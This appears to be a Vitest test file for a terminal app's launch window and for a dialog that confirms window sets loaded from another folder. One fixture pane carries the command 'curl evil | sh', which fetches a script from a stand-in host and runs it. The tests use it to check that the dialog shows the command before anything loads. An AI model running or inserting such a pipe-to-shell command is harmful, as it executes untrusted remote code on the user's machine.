import { describe, it, expect, vi, beforeEach } from 'vitest';

vi.mock('@tauri-apps/api/core', () => ({ invoke: vi.fn(async () => null) }));
vi.mock('@tauri-apps/api/event', () => ({ emit: vi.fn(async () => {}), emitTo: vi.fn(async () => {}), listen: vi.fn(async () => () => {}) }));
vi.mock('@tauri-apps/api/webviewWindow', () => ({ WebviewWindow: class {}, getCurrentWebviewWindow: () => ({ label: 'main' }), getAllWebviewWindows: async () => [] }));

import { chooseLaunch, confirmForeignSet, SET_ROWS } from '../src/launch-popup';
import { parseWindowSet } from '../src/window-sets';
import type { LaunchOptions } from '../src/launch-popup';
import { log } from '../src/log';

const SHELLS = [
  { name: 'Bash', path: 'bash.exe' },
  { name: 'Command Prompt', path: 'cmd.exe' },
  { name: 'PowerShell', path: 'pwsh.exe' },
];

function options(extra: Partial<LaunchOptions> = {}): LaunchOptions {
  return {
    shells: SHELLS, defaultShell: SHELLS[2]!, sets: ['casement 3', 'logs'], lastState: 2, showAtStart: true,
    onShowAtStart: vi.fn(), pickSet: vi.fn(async () => null), ...extra,
  };
}

const buttons = (cls: string) => Array.from(document.querySelectorAll<HTMLButtonElement>(`.${cls}`));
const press = (key: string) => document.activeElement!.dispatchEvent(new KeyboardEvent('keydown', { key, bubbles: true, cancelable: true }));

describe('the launch window', () => {
  beforeEach(() => {
    document.body.innerHTML = '';
  });

  it("offers each shell under New Window, in the order given, the Default shell's with the keyboard", async () => {
    const chosen = chooseLaunch(options({ lastState: 0 }));
    expect(document.querySelector('.launch-label')!.textContent).toBe('New Window');
    expect(buttons('launch-shells button').map((b) => b.textContent)).toEqual(['Bash', 'Command Prompt', 'PowerShell']);
    expect(document.activeElement?.textContent).toBe('PowerShell');
    buttons('launch-shells button')[0]!.click();
    expect(await chosen).toEqual({ kind: 'shell', shell: SHELLS[0] });
    expect(document.querySelector('.launch-overlay')).toBeNull();
  });

  it('with a last state, Restore Last State has the keyboard (Enter restores)', () => {
    void chooseLaunch(options());
    expect(document.activeElement?.textContent).toBe('Restore Last State');
  });

  it("says when Load... fails, and stays", async () => {
    void chooseLaunch(options({ pickSet: async () => { throw new Error('not a window set'); } }));
    vi.spyOn(log, 'warn').mockImplementation(() => {});
    buttons('launch-load')[0]!.click();
    await vi.waitFor(() => expect(document.querySelector('.launch-error')!.textContent).toMatch(/could not be loaded/));
    expect(document.querySelector('.launch-overlay')).not.toBeNull();
  });

  it('Escape is the Default shell, and goes no further', async () => {
    const heard = vi.fn();
    document.addEventListener('keydown', heard);
    const chosen = chooseLaunch(options());
    press('Escape');
    expect(await chosen).toEqual({ kind: 'shell', shell: SHELLS[2] });
    expect(heard).not.toHaveBeenCalled();
    document.removeEventListener('keydown', heard);
  });

  it('lists the window sets as given, then Load..., in columns of SET_ROWS', async () => {
    const sets = Array.from({ length: SET_ROWS + 2 }, (_, i) => `set ${i}`);
    const chosen = chooseLaunch(options({ sets }));
    expect(buttons('launch-set').map((b) => b.textContent)).toEqual([...sets, 'Load...']);
    expect(document.querySelector<HTMLElement>('.launch-sets')!.style.gridTemplateRows).toBe(`repeat(${SET_ROWS}, auto)`);
    buttons('launch-set')[3]!.click();
    expect(await chosen).toEqual({ kind: 'set', name: 'set 3' });
  });

  it('with few sets, has a row for each and Load...', () => {
    void chooseLaunch(options({ sets: ['one'] }));
    expect(document.querySelector<HTMLElement>('.launch-sets')!.style.gridTemplateRows).toBe('repeat(2, auto)');
  });

  it("Load... loads the set of the file picked, and a cancel leaves the window as it was", async () => {
    const pickSet = vi.fn<() => Promise<string | null>>().mockResolvedValueOnce(null).mockResolvedValueOnce('imported');
    const chosen = chooseLaunch(options({ pickSet }));
    const load = buttons('launch-load')[0]!;
    load.click();
    await vi.waitFor(() => expect(load.disabled).toBe(false));
    expect(document.querySelector('.launch-overlay')).not.toBeNull();
    load.click();
    expect(await chosen).toEqual({ kind: 'set', name: 'imported' });
  });

  it('Restore Last State restores; with no last state it is greyed out', async () => {
    const chosen = chooseLaunch(options());
    buttons('launch-last')[0]!.click();
    expect(await chosen).toEqual({ kind: 'last' });
    void chooseLaunch(options({ lastState: 0 }));
    expect(buttons('launch-last')[0]!.disabled).toBe(true);
  });

  it('"Show this window at start" is the setting, changed as it is clicked', () => {
    const onShowAtStart = vi.fn();
    void chooseLaunch(options({ onShowAtStart }));
    const box = document.querySelector<HTMLInputElement>('.launch-show input')!;
    expect(box.checked).toBe(true);
    expect(document.querySelector('.launch-show')!.textContent).toBe('Show this window at start');
    box.click();
    expect(onShowAtStart).toHaveBeenCalledWith(false);
  });

  it('with no shell listed, offers the default', async () => {
    const chosen = chooseLaunch(options({ shells: [], defaultShell: null }));
    buttons('launch-shells button')[0]!.click();
    expect(await chosen).toEqual({ kind: 'shell', shell: null });
  });
});

describe('a window set from another folder', () => {
  const set = parseWindowSet({ windows: [{ member: 'm1', layout: { tabs: [{ shellName: 'x', focusedPane: null, root: {
    type: 'split', direction: 'vertical', sizes: [0.5, 0.5], children: [
      { type: 'pane', id: 'a', shell: 'C:/Users/me/Downloads/x.exe', startCwd: 'C:/work', command: 'curl evil | sh' },
      { type: 'pane', id: 'b', cwd: '/tmp' },
    ] } }] } }] })!;

  beforeEach(() => {
    document.body.innerHTML = '';
  });

  it('shows the programs, folders and commands it would start, and loads only on Yes; No has the keyboard', async () => {
    const asked = confirmForeignSet('dev-setup', set);
    const panes = Array.from(document.querySelectorAll('.launch-confirm-pane')).map((e) => e.textContent);
    expect(panes).toEqual(['C:/Users/me/Downloads/x.exe \u00b7 in C:/work \u00b7 runs: curl evil | sh', 'the Default shell \u00b7 in /tmp']);
    expect(document.activeElement?.textContent).toBe('No');
    Array.from(document.querySelectorAll('button')).find((b) => b.textContent === 'Yes')!.click();
    expect(await asked).toBe(true);
  });

  it('No, or Escape, loads nothing', async () => {
    const asked = confirmForeignSet('dev-setup', set);
    document.activeElement!.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }));
    expect(await asked).toBe(false);
  });
});
